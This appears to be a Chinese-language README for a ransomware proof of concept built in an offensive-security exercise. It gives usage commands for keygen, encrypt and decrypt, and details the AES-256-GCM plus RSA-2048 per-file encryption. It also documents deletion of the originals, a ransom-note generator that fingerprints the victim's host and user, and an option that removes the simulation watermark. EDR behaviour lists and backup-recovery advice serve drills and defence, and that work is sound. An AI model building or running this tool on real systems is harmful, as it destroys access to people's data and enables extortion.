# t14 — 勒索软件 PoC（授权演练 / CTF）

> **授权假设**：本目录中的工具只应在一个**一次性、无真实数据、可随时销毁的隔离 VM**
> 中运行。所有路径与默认值都按演练设计；不要在生产机、共享盘或挂载的真实数据上执行。

## 交付物

| 文件 | 说明 |
|---|---|
| `ransom_poc.py` | 单文件 PoC：`keygen` / `encrypt` / `decrypt` / `verify` / `selftest` |
| `note_template.txt` | 勒索信模板（`string.Template` 占位符，可自行修改） |
| `selftest.log` | 最近一次完整自测输出（32/32 PASS） |
| `_selftest_*/` | 自测产物：伪造数据、密钥、备份、篡改样本（默认保留供取证） |
| `_demo/` | 端到端人工演示的产物（已解密，含演示密钥） |

## 快速开始

```bash
cd /root/Desktop/offsec-skill/runs/t14

# 1) 生成 RSA-2048 主密钥（私钥 chmod 600）
python3 ransom_poc.py keygen --out-dir keys

# 2) 先预演：只打印将加密/跳过的文件，不改盘
python3 ransom_poc.py encrypt --target /tmp/lab-victim \
    --pubkey keys/master_public.pem --dry-run

# 3) 实际加密（必须 --yes；建议同时留一份备份）
python3 ransom_poc.py encrypt --target /tmp/lab-victim \
    --pubkey keys/master_public.pem --yes \
    --max-size 8M --backup-dir /tmp/lab-backup

# 4) 解密前先只读校验（不写盘）
python3 ransom_poc.py verify --target /tmp/lab-victim \
    --privkey keys/master_private.pem

# 5) 解密 + 逐文件校验
python3 ransom_poc.py decrypt --target /tmp/lab-victim \
    --privkey keys/master_private.pem

# 6) 完整自测（造假数据 -> 加密 -> 不可读 -> 错钥/篡改拒绝 -> 解密 -> 字节一致）
python3 ransom_poc.py selftest
```

## 加密设计（双加密）

```
每个文件：
  file_key  <- 32 字节 CSPRNG
  nonce     <- 12 字节 CSPRNG
  wrapped   <- RSA-2048-OAEP(SHA-256).encrypt(file_key)      # 256 B
  ct||tag   <- AES-256-GCM(file_key, nonce, plaintext, AAD=header_core)

文件头（.locked 开头，二进制 + JSON）：
  "RNSPOC1\0" | u32 header_len | {"core":{...},"tag":b64} | ciphertext
  core = {v, alg, kid, name(b64), size, sha256, nonce, wrapped, mtime_ns, mode}
```

- **AAD 绑定头部**：`name/size/sha256/kid/mode/mtime` 任一被改，GCM 认证即失败。
- `.locked` 文件名 = 原文件名 + `.locked`；原始相对路径同时保存在头部 `name` 里。
- `key_id = SHA-256(公钥 DER)[:16]`，写进每个文件头，用于解密前整体预检。
- 随机数据密钥 + RSA 封装，避免“一把 AES 密钥重复使用”；RSA 只封装 32 字节密钥，
  大文件仍走 AES-GCM。若想换 X25519，只需替换 `encrypt_blob`/`decrypt_blob` 中的
  封装层（X25519 + HKDF-SHA256 派生 KEK，其余不变）。

### 密文头部实样

```
00000000: 524e 5350 4f43 3100 0000 0291 7b22 636f  RNSPOC1.....{"co
00000010: 7265 223a 7b22 616c 6722 3a22 4145 532d  re":{"alg":"AES-
00000020: 3235 362d 4743 4d2b 5253 412d 3230 3438  256-GCM+RSA-2048
00000030: 2d4f 4145 502d 5348 4132 3536 222c 226b  -OAEP-SHA256","k
```

## 排除清单与安全阈值

| 类别 | 规则 |
|---|---|
| 系统目录 | `/proc /sys /dev /boot /etc /bin /sbin /lib /lib64 /usr /var /run /snap` 及其子目录 |
| 目录名 | `node_modules .git .svn .hg .venv venv __pycache__ .cache Windows System32 SysWOW64 "Program Files" $Recycle.Bin "System Volume Information" lost+found` 等 |
| 可执行后缀 | `.exe .dll .sys .so .dylib .msi .scr .com .drv .efi .ocx .cpl .lnk` |
| 隐藏项 | 名称以 `.` 开头的文件/目录（`--include-hidden` 可关闭该排除） |
| 其他 | 符号链接、非普通文件、已有 `.locked`、本工具产物（note/manifest/temp） |
| 大小上限 | 默认 8 MiB（`--max-size`），超限跳过并计数 |
| 数量上限 | 默认 10000 文件（`--max-files`），防止误扫大盘 |

**目标护栏（不可用 `--force` 绕过系统目录保护）**

- 拒绝 `/`、家目录本身，以及上面系统目录及其子目录作为 `--target`；
- 拒绝 `--target` 包含本工具自身（除非 `--force`）；
- 拒绝 `--backup-dir` 位于 `--target` 内（否则备份也会被加密）；
- 未加 `--yes` 只打印计划并退出码 2；`--dry-run` 退出码 0。

## 勒索信生成器

- 模板：`note_template.txt`（或 `--note-template FILE`），占位符用 `string.Template`。
- 受害者指纹：主机名、用户、OS、文件数、总字节数、`note_id`、`key_id`、
  `victim_id = SHA-256(hostname|username|note_id)[:16]`、UTC 时间。
- 文件名：`README_RESTORE_<note_id>.txt`；默认写在 target 根目录，
  `--note-per-dir` 时每个含密文的目录再放一份。
- 默认带 `[SIMULATION]` 演练水印；`--no-simulation` 可关闭（仅用于桌面推演展示）。
- 联系方式/钱包为 `.invalid` 邮箱与占位地址，不指向任何真实服务。

## 解密器与“防假解密器”

`decrypt` / `verify` 的执行顺序：

1. **key-id 预检**：读取所有 `.locked` 头部，只要有任意一个 `kid` 与私钥不匹配，
   立即以退出码 **3** 中止，**不写任何文件**。错误信息包含双方 kid 与样本路径。
2. **RSA 解封**：用私钥解密 `wrapped`，失败记 `IntegrityError`。
3. **GCM 认证**：`AESGCM.decrypt(nonce, ct||tag, AAD=core)`；篡改头部或密文都会失败。
4. **SHA-256 复核**：明文哈希必须等于头部 `sha256`，长度必须等于 `size`。
5. **路径安全**：头部 `name` 必须是相对路径，拒绝 `..`/绝对路径/越界目标。
6. 只有 2–5 全部通过才 `atomic_write` 落盘；任何失败都保留 `.locked` 原样。

因此：错私钥 → 整体退出 3；单文件篡改 → 该文件退出 1 且不产生明文；
不存在“假解密器跑完显示成功但文件损坏”的路径。`verify` 是同一套校验的只读版本。

## 自测结果（完整自测：造假数据 → 加密 → 不可读 → 解密 → 字节一致）

`selftest.log` 摘要（32/32 PASS）：

```
[PASS] tree_built — 16 entries, 8 to encrypt
[PASS] keygen — rc=0
[PASS] private_key_mode — 0o600
[PASS] key_id_printed — f866312eb0d08f9b
[PASS] safety_refuses_root — rc=2
[PASS] safety_refuses_etc — rc=2
[PASS] dry_run_no_changes — rc=0, locked=0
[PASS] encrypt_rc — rc=0
[PASS] encrypted_set — 8 locked == 8 expected
[PASS] originals_removed — all plaintext paths gone
[PASS] exclusions_untouched — 7 excluded + symlink
[PASS] symlink_skipped — outside_link.txt still a symlink
[PASS] backup_byte_identical — 8 files copied before encryption
[PASS] ciphertext_unreadable — no marker/plaintext in any .locked
[PASS] ransom_note_fingerprint — 4 notes; host/user/count/simulation present
[PASS] note_per_dir — 4 notes in tree
[PASS] manifest — entries=8, note_id=RN-ED7A3FB9
[PASS] wrong_key_rejected — rc=3
[PASS] wrong_key_no_writes — locked 8->8, plaintext=False
[PASS] tamper_detected — rc=1, no plaintext written
[PASS] verify_ok — rc=0
[PASS] verify_wrong_key — rc=3
[PASS] decrypt_rc — rc=0
[PASS] locked_removed — 0 .locked left
[PASS] bytes_identical — 8 files byte-for-byte
[PASS] empty_file_preserved — 0 B
[PASS] mode_restored — 0o640
[PASS] mtime_restored — 1600000000
[PASS] exclusions_still_untouched
[PASS] artifacts_cleaned — 0 left
[PASS] backup_survives_decrypt — restore-from-backup path intact
[PASS] decrypt_idempotent — rc=0

SELFTEST PASSED 32/32
```

人工演示的关键证据：

```
BEFORE_SHA=4990380f049c20cc5bd92eb870603e14c26d86c092d3f9c36b9409982f402fbf
canary grep in ciphertext: NO PLAINTEXT FOUND
verify: 可恢复 2 / 失败 0
decrypt: 恢复成功 2 / 失败 0
AFTER_SHA=4990380f049c20cc5bd92eb870603e14c26d86c092d3f9c36b9409982f402fbf
BYTE_IDENTICAL=YES
```

测试覆盖：空文件、1 字节、32 KiB 随机二进制、Unicode 文件名、空格与 `&`、
深层嵌套、超限大文件、隐藏文件/隐藏目录、`node_modules`、`.exe`、`System32`、
外部符号链接、错私钥、密文单字节篡改、重复解密幂等、模式与 mtime 恢复。

## 行为清单（用于 EDR / 沙箱对照）

| 行为 | 内容 |
|---|---|
| 写入文件 | `<target>/**/*.locked`、`README_RESTORE_<id>.txt`、`_RNSPOC_MANIFEST.json` |
| 删除文件 | 加密成功后对原文件 `unlink`（**非安全擦除**，磁盘可能残留） |
| 备份（可选） | `--backup-dir` 下按相对路径 `copy2` 原始副本 |
| 网络 | **无**（不联网、无 C2、无 DNS/HTTP） |
| 持久化 | **无**（不写 cron/systemd/注册表/启动项） |
| 提权 | **无** |
| 常驻/子进程 | **无**（正常命令不 spawn；只有 `selftest` 为驱动 CLI 启动子进程） |
| 加密算法 | AES-256-GCM（每文件随机密钥） + RSA-2048-OAEP(SHA-256) |
| 最大单文件 | 默认 8 MiB，可配置 |
| 停止开关 | `--dry-run`、Ctrl-C/SIGTERM（当前文件完成后停）、`--stop-after N`、`--max-files` |

## 隔离 VM 测试步骤

1. 新建快照/一次性 VM（无共享文件夹、无生产凭据、无云盘挂载）。
2. 仅把本目录复制进 VM；准备一个专用演练目录，如 `/tmp/lab-victim`。
3. 放入假数据（文档、图片、二进制均可），记录 `sha256sum` 基线。
4. 按“快速开始”执行 `dry-run → encrypt → verify → decrypt`。
5. 对照本文“行为清单”检查 EDR/审计日志；测试结束直接回滚快照或销毁 VM。

**清理 / kill switch**

```bash
# 中断正在运行的加密：Ctrl-C（完成当前文件后停止并写 manifest）
# 或启动时限制： --stop-after 10 --max-files 500

# 演练结束删除产物（在一次性 VM 内）
rm -rf /tmp/lab-victim /tmp/lab-backup keys
```

## 如何从备份恢复

> 这是本 PoC 唯一推荐的“真实恢复”路径。**不要支付**，也不要把私钥交给任何第三方。

### 1. 先止损（顺序很重要）

1. 立即断开该机器网络，但**不要关机、不要重启、不要在该磁盘上安装/运行任何东西**。
2. 保留内存与磁盘镜像用于取证；把受影响磁盘设为只读再操作。
3. 确认备份系统本身没有被挂载写入、没有被同一凭据域污染。

### 2. 从 3-2-1 备份恢复（不需要私钥）

优先使用**离线副本 / 不可变快照 / WORM 存储**，按目录整体恢复，不要只挑几个文件：

```bash
# 示例：从演练备份目录恢复（本工具 --backup-dir 生成的副本）
rsync -a --checksum /tmp/lab-backup/ /tmp/lab-restore/
```

恢复后逐个文件核对哈希。基线哈希应来自加密前记录，或来自备份系统自身的校验和：

```bash
cd /tmp/lab-restore
find . -type f -print0 | sort -z | xargs -0 sha256sum > /tmp/restore.sha256
diff <(sort /tmp/baseline.sha256) /tmp/restore.sha256 && echo "RESTORE VERIFIED"
```

本 PoC 的自测 `backup_byte_identical` / `backup_survives_decrypt` 两项即验证了：
`--backup-dir` 中的副本与原始文件**字节级一致**，且解密流程不会改动备份。

### 3. 若有授权演练的私钥（仅限自己的数据）

```bash
# 先只读校验，确认密钥/密文匹配且未被篡改
python3 ransom_poc.py verify --target /tmp/lab-victim --privkey keys/master_private.pem

# 再实际解密（先 --dry-run 看计划；失败文件会保留 .locked）
python3 ransom_poc.py decrypt --target /tmp/lab-victim --privkey keys/master_private.pem
```

解密器对每个文件校验 GCM tag + SHA-256，失败不会覆盖或删除任何东西；
若提示 `key id mismatch`（退出码 3），说明私钥不对，换正确私钥或改走备份恢复。

### 4. 恢复后的收尾

- 轮换该主机上出现过的所有凭据/令牌/SSH key；
- 检查横向移动与持久化痕迹（cron、systemd、authorized_keys、启动项）；
- 用恢复后的哈希清单做一次全量比对，确认没有遗漏；
- 保留原始磁盘镜像与日志，直到取证结束。

### 5. 演练环境清理

一次性 VM 直接回滚快照/销毁即可；若保留，删除 `.locked`、`README_RESTORE_*.txt`、
`_RNSPOC_MANIFEST.json` 与测试密钥，避免误用。

## 限制与说明

- 原文件仅 `unlink`，未做安全擦除：这是**有意的 PoC 安全属性**，便于演练恢复；
  真实勒索软件常覆写，本工具不提供该能力。
- 不做持久化、横向移动、提权、网络回传、反分析/免杀；这些不在本 PoC 范围。
- 加密是单线程、整文件读入内存（受 `--max-size` 限制），不适合超大目录压测。
- 头部/manifest 未做签名；manifest 仅用于自测统计，解密器不依赖它。
- 仅在 Linux 上验证（Python 3.10 + cryptography 3.4.8）；路径分隔符按 POSIX 处理。

---

**再次声明**：仅限授权的一次性隔离环境。对非自有数据运行属于违法行为。
